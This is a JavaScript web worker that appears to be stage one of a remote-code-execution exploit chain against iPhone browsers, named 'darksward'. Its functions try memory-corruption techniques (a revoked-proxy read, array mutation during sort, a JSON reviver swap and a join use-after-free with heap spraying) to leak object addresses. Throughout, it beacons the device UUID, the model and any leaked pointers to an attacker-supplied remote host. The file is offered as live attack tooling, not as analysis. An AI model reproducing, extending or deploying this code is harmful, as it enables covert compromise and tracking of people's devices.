var SERVER_LOG = true;
var host = "";
var logStart = Date.now();
var logEntryID = 0;
var device_model = "iPhone";
self.__ds_uuid = self.__ds_uuid || ("DS266-" + Math.random().toString(16).slice(2) + Date.now().toString(16));

function originOf() {
    return String(host || "").replace(/\/darksward\/?$/, "").replace(/\/+$/, "");
}
function print(x) {
    var out = ("[" + (Date.now() - logStart) + "ms] ").padEnd(10) + String(x);
    if (!SERVER_LOG) return;
    var obj = { u: self.__ds_uuid, lid: logEntryID++, text: out, c: "darksward", pv: "26.6" };
    var req = Object.keys(obj).map(function (k) { return encodeURIComponent(k) + "=" + encodeURIComponent(obj[k]); }).join("&");
    try {
        var xhr = new XMLHttpRequest();
        xhr.open("GET", originOf() + "/log.html?" + req, false);
        xhr.send(null);
    } catch (e) {}
}
function sendBeacon(payload) {
    try {
        var origin = originOf();
        if (!origin) return;
        var extra = payload && payload.extra;
        var q = "u=" + encodeURIComponent(self.__ds_uuid)
            + "&c=darksward&pv=26.6&m=" + encodeURIComponent(String(device_model || "iPhone"))
            + "&stage=" + encodeURIComponent(String((payload && payload.stage) || "s1-v8"))
            + "&status=" + encodeURIComponent(String((payload && payload.execStatus) || "running"));
        if (extra !== undefined && extra !== null)
            q += "&x=" + encodeURIComponent(typeof extra === "string" ? extra : JSON.stringify(extra)).slice(0, 1800);
        var xhr = new XMLHttpRequest();
        xhr.open("GET", origin + "/beacon?" + q, false);
        xhr.send(null);
    } catch (eB) {}
}
var _cbuf = new ArrayBuffer(8);
var _f64 = new Float64Array(_cbuf);
var _u64 = new BigUint64Array(_cbuf);
function f2i(x) { _f64[0] = x; return _u64[0]; }
function isPtr(b) {
    try { b = BigInt(b); } catch (e) { return false; }
    if (b <= 0x10000n) return false;
    if (b === 0x402abd70a3d70a3dn) return false;
    if ((b & 0x7n) !== 0n) return false;
    if ((b & 0x7ff0000000000000n) === 0x7ff0000000000000n) return false;
    var top = b >> 48n;
    if (top === 0x1an || top === 0x1en || top === 0x1n || top === 0xfffen) return true;
    if (top !== 0n) return false;
    return true;
}
function hex(b) {
    try { return "0x" + BigInt(b).toString(16); } catch (e) { return "na"; }
}
function gcSpray(n) {
    var i, junk = [];
    for (i = 0; i < n; i++) junk.push(new ArrayBuffer(0x8000));
    junk = null;
    junk = [];
    for (i = 0; i < n; i++) junk.push({ a: i, b: 1.1, c: { d: i } });
    return junk;
}

function tryTailUaf() {
    print("v8 tail-uaf join");
    sendBeacon({ stage: "s1-tail", execStatus: "running" });
    function victim(a) {
        "use strict";
        return a.join();
    }
    var warm = [{ toString: function () { return "x"; } }];
    var i, r;
    for (i = 0; i < 180000; i++) victim(warm);
    var seen = [];
    var payload = [{
        toString: function () {
            var sp = gcSpray(80);
            seen.push(sp[0]);
            return "y";
        }
    }];
    sendBeacon({ stage: "s1-tail-go" });
    try { r = victim(payload); } catch (e) {
        sendBeacon({ stage: "s1-tail-throw", extra: { e: String(e).slice(0, 80) } });
        return { crash: 1 };
    }
    print("tail ret " + typeof r + " " + String(r).slice(0, 40));
    sendBeacon({ stage: "s1-tail-ret", extra: { t: typeof r, v: String(r).slice(0, 40) } });
    return null;
}

function tryProxy() {
    print("v8 proxy-revoke");
    sendBeacon({ stage: "s1-proxy", execStatus: "running" });
    var target = { a: 1.1, b: { m: 0x41 } };
    var rec;
    try { rec = Proxy.revocable(target, { get: function (o, k) { return o[k]; } }); } catch (e) {
        sendBeacon({ stage: "s1-proxy", extra: { e: "no-revocable" } });
        return null;
    }
    function rd(p) { return p.a; }
    var i, r;
    for (i = 0; i < 180000; i++) rd(rec.proxy);
    target = null;
    rec.revoke();
    gcSpray(60);
    try { r = rd(rec.proxy); } catch (e) {
        sendBeacon({ stage: "s1-proxy", extra: { e: String((e && e.name) || e).slice(0, 40) } });
        return null;
    }
    print("proxy rd typeof=" + typeof r + " v=" + String(r).slice(0, 24));
    if (typeof r === "number") {
        var bits = f2i(r);
        sendBeacon({ stage: "s1-proxy", extra: { t: "number", bits: hex(bits), ptr: isPtr(bits) ? 1 : 0 } });
        if (isPtr(bits)) return { addrof: bits, via: "proxy" };
    } else {
        sendBeacon({ stage: "s1-proxy", extra: { t: typeof r, v: String(r).slice(0, 24) } });
    }
    return null;
}

function trySort() {
    print("v8 sort-compact");
    sendBeacon({ stage: "s1-sort", execStatus: "running" });
    var a = [];
    var i, flipped = 0, spray = [];
    for (i = 0; i < 96; i++) a[i] = i + 0.1;
    try {
        a.sort(function (x, y) {
            if (!flipped) {
                flipped = 1;
                a.length = 0;
                for (i = 0; i < 64; i++) spray.push({ k: i, v: 1.1 });
                for (i = 0; i < 64; i++) a[i] = spray[i];
            }
            return 0;
        });
    } catch (e) {
        sendBeacon({ stage: "s1-sort", extra: { e: String(e).slice(0, 80) } });
        return null;
    }
    var sample = [];
    for (i = 0; i < Math.min(a.length, 6); i++) {
        sample.push(typeof a[i] + ":" + String(a[i]).slice(0, 16));
    }
    print("sort len=" + a.length + " " + sample.join("|"));
    sendBeacon({ stage: "s1-sort", extra: { n: a.length, sample: sample, flipped: flipped } });
    if (typeof a[0] === "number" && isPtr(f2i(a[0]))) return { addrof: f2i(a[0]), via: "sort" };
    return null;
}

function tryJson() {
    print("v8 json-reviver");
    sendBeacon({ stage: "s1-json", execStatus: "running" });
    var holder = { x: 1 };
    var r;
    try {
        r = JSON.parse('{"a":1,"b":2}', function (k, v) {
            if (k === "b") {
                this.a = holder;
                gcSpray(40);
            }
            return v;
        });
    } catch (e) {
        sendBeacon({ stage: "s1-json", extra: { e: String(e).slice(0, 60) } });
        return null;
    }
    sendBeacon({ stage: "s1-json", extra: { t: typeof (r && r.a), v: String(r && r.a).slice(0, 24) } });
    return null;
}

self.onmessage = function (ev) {
    var data = ev.data || {};
    var t = data.type;
    if (t === "stage1_rce" || t === "stage1_ios26" || t === "stage1") {
        host = data.desiredHost || "";
        SERVER_LOG = data.SERVER_LOG !== undefined ? data.SERVER_LOG : true;
        device_model = data.hw_model || data.model || data.device_model || device_model;
        self.__ds_uuid = data.deviceUUID || data.u || self.__ds_uuid;
        sendBeacon({ stage: "s1-v8", execStatus: "running" });
        print("26.6 worker v8");
        var hit = null;
        try { hit = tryProxy(); } catch (e1) {
            print("proxy throw " + e1);
            sendBeacon({ stage: "s1-proxy-crash", extra: { e: String(e1).slice(0, 100) } });
        }
        if (!hit) {
            try { hit = trySort(); } catch (e2) {
                print("sort throw " + e2);
                sendBeacon({ stage: "s1-sort-crash", extra: { e: String(e2).slice(0, 100) } });
            }
        }
        if (!hit) {
            try { tryJson(); } catch (e3) {
                sendBeacon({ stage: "s1-json-crash", extra: { e: String(e3).slice(0, 100) } });
            }
        }
        if (!hit) {
            try { hit = tryTailUaf(); } catch (e4) {
                print("tail throw " + e4);
                sendBeacon({ stage: "s1-tail-crash", extra: { e: String(e4).slice(0, 100) } });
            }
        }
        if (hit && hit.addrof && isPtr(hit.addrof)) {
            print("v8 addrof " + hex(hit.addrof) + " via " + hit.via);
            sendBeacon({ stage: "s1-v8-addrof", extra: { addr: hex(hit.addrof), via: hit.via } });
            sendBeacon({ stage: "s1-v8-noprims", extra: { reason: "addrof-only", via: hit.via } });
        } else {
            print("v8 no prims");
            sendBeacon({ stage: "s1-v8-fail", extra: { via: hit && hit.via ? hit.via : "none" } });
        }
    }
};
print("rce_worker_26.6 v8 ready");
